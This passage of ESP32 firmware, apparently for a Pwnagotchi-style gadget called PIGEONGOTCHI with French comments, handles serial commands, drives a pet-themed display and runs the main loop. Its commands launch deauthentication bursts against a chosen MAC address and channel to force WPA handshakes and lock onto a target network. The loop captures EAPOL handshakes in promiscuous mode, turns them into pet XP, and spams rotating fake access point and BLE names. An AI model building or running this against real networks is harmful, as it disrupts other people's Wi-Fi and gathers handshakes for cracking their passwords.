          if (sscanf(buf.c_str() + 4, "%x:%x:%x:%x:%x:%x:%d", &m0, &m1, &m2, &m3, &m4, &m5, &ch) == 7 && ch >= 1 && ch <= 14) {
            uint8_t mb[6] = {(uint8_t)m0, (uint8_t)m1, (uint8_t)m2, (uint8_t)m3, (uint8_t)m4, (uint8_t)m5};
            setStatus("[FHS] force handshake en cours...", 4000);
            bool okx = deauthBurst(mb, (uint8_t)ch, 8);
            Serial.println(okx ? "OK:fhs" : "ERR:fhs injection");
          } else Serial.println("ERR:FHS:mac:chan");
        } else if (buf.startsWith("TGT:")) {
          unsigned int b0, b1, b2, b3, b4, b5;
          if (sscanf(buf.c_str() + 4, "%x:%x:%x:%x:%x:%x", &b0, &b1, &b2, &b3, &b4, &b5) == 6) {
            uint8_t mb[6] = {(uint8_t)b0, (uint8_t)b1, (uint8_t)b2, (uint8_t)b3, (uint8_t)b4, (uint8_t)b5};
            bool found = false;
            for (uint16_t i = 0; i < apCount; i++) {
              if (memcmp(aps[i].bssid, mb, 6) == 0) {
                strlcpy(targetSsid, aps[i].ssid, sizeof(targetSsid));
                hasTarget = true; found = true;
                setStatus((String("[CIBLE] ") + String(aps[i].ssid)).c_str(), 5000);
                Serial.println("[pwn] cible -> " + String(aps[i].ssid));
                break;
              }
            }
            if (!found) { setStatus("cible inconnue", 3000); Serial.println("ERR:cible absente de la liste"); }
          } else Serial.println("ERR:TGT:mac");
        } else if (buf.equalsIgnoreCase("TGTOFF")) {
          hasTarget = false; targetSsid[0] = 0;
          setStatus("cible liberee", 3000);
          Serial.println("[pwn] cible OFF");
        } else if (buf.equalsIgnoreCase("PING")) {
          Serial.println("OK:pong");
        } else {
          Serial.println("ERR:unknown cmd");
        }
      }
      buf = "";
    } else if (buf.length() < 64) {
      buf += c;
    }
  }
}

// ---------------- setup / loop ----------------
void setup() {
  Serial.begin(115200);
  delay(300);
  Serial.println("\n[pwn] PIGEONGOTCHI start");
  loadPet();

  pinMode(PIN_BACKLIGHT, OUTPUT);
  digitalWrite(PIN_BACKLIGHT, HIGH);
  pinMode(BTN1, INPUT_PULLUP); // si pullups absents, la lecture reste stable enough
  pinMode(BTN2, INPUT_PULLUP);
  attachInterrupt(digitalPinToInterrupt(BTN1), btnIsr, CHANGE);
  attachInterrupt(digitalPinToInterrupt(BTN2), btnIsr, CHANGE);

  tft.init();
  ACC_C = tft.color565(114, 222, 194);
  ACC_O = tft.color565(255, 181, 69);
  tft.setRotation(1); // paysage 240x135 (si l'image est a l'envers -> passer a 3)
  tft.fillScreen(TFT_BLACK);
  drawStudioSig(tft, (240 - 52) / 2, 4, 2);
  int tw;
  tft.setTextColor(TFT_WHITE);
  tw = tft.textWidth("PIGEONGOTCHI", 4);
  int sx = (240 - tw) / 2; if (sx < 2) sx = 2;
  tft.drawString("PIGEONGOTCHI", sx, 26, 4);
  tft.setTextColor(ACC_O);
  tw = tft.textWidth("# PIGEONS STUDIO #", 2);
  tft.drawString("# PIGEONS STUDIO #", (240 - tw) / 2, 68, 2);
  tft.setTextColor(TFT_DARKGREY);
  tw = tft.textWidth("scanning the aether...", 2);
  tft.drawString("scanning the aether...", (240 - tw) / 2, 92, 2);
  // capture air (integration firmware d'avant ESPwn32)
  WiFi.mode(WIFI_STA);
  esp_wifi_set_promiscuous_rx_cb(&promCb);
  ensurePromisc();
}

void loop() {
  static uint32_t lastUi = 0;

  pollSerial();

  // diffusion d'état passive pour le soft de contrôle
  static uint32_t lastStatus = 0;
  if (millis() - lastStatus > 5000) { lastStatus = millis(); Serial.println(petStatusJson()); }

  // scan WiFi périodique
  if (millis() - lastScanMs > SCAN_INTERVAL_MS) doScan();

  handleButtons();

  // nourrir la creature avec du vrai air : handshakes EAPOL = XP (esprit Pwnagotchi)
  static uint32_t lastEp = 0;
  if (pkEapol > lastEp) {
    uint32_t dlt = pkEapol - lastEp; lastEp = pkEapol;
    uint32_t gain = dlt * 2UL; if (gain > 20UL) gain = 20UL;
    pet.xp += gain; lastXpGainMs = millis();
    char b[56]; snprintf(b, sizeof(b), "+%lu xp: %lu handshake%s sniffes", (unsigned long)gain, (unsigned long)dlt, dlt > 1 ? "s" : "");
    setStatus(b, 6000);
    while (pet.xp >= xpForLevel(pet.level)) pet.level++;
    savePet();
    Serial.println("[pwn] EAPOL x" + String((unsigned long)dlt));
  }

  // BRUIT cyclique : nouvel AP poétique + nom BLE toutes les 5 s
  if (spamOn && millis() - lastSpamMs > 5000) {
    lastSpamMs = millis();
    spamName(apSsid, sizeof(apSsid));
    WiFi.softAPdisconnect(true); delay(20); WiFi.softAP(apSsid);
#ifdef HAVE_BLE
    bleedApply(apSsid);
#endif
    Serial.println("[pwn] BRUIT cycle ap=" + String(apSsid));
  }

  // animation clignement
  if (millis() - blinkPhase > BLINK_EVERY_MS) {
    blinkPhase = millis();
    eyesClosed = !eyesClosed;
    delay(eyesClosed ? 140 : 0);
  }

  // redraw écran selon la page courante (0 = creature, 1 = scan, 2 = air, 3 = etat)
  if (millis() - lastUi > UI_REFRESH_MS) {
    lastUi = millis();
    Mood m = currentMood();
    if (page == 0) { drawFace(m, eyesClosed); drawUI(m); drawStudioSig(tft, 4, 116, 2); tft.setTextColor(TFT_DARKGREY); tft.drawString("PIGEONS//STUDIO", 60, 120, 1); }
    else if (page == 1) drawScanPage();
    else if (page == 2) drawAirPage();
    else drawStatPage(m);
  }

  // auto-save tranquille
  static uint32_t lastSave = 0;
  if (millis() - lastSave > 60000) { lastSave = millis(); savePet(); }

  delay(10);
}
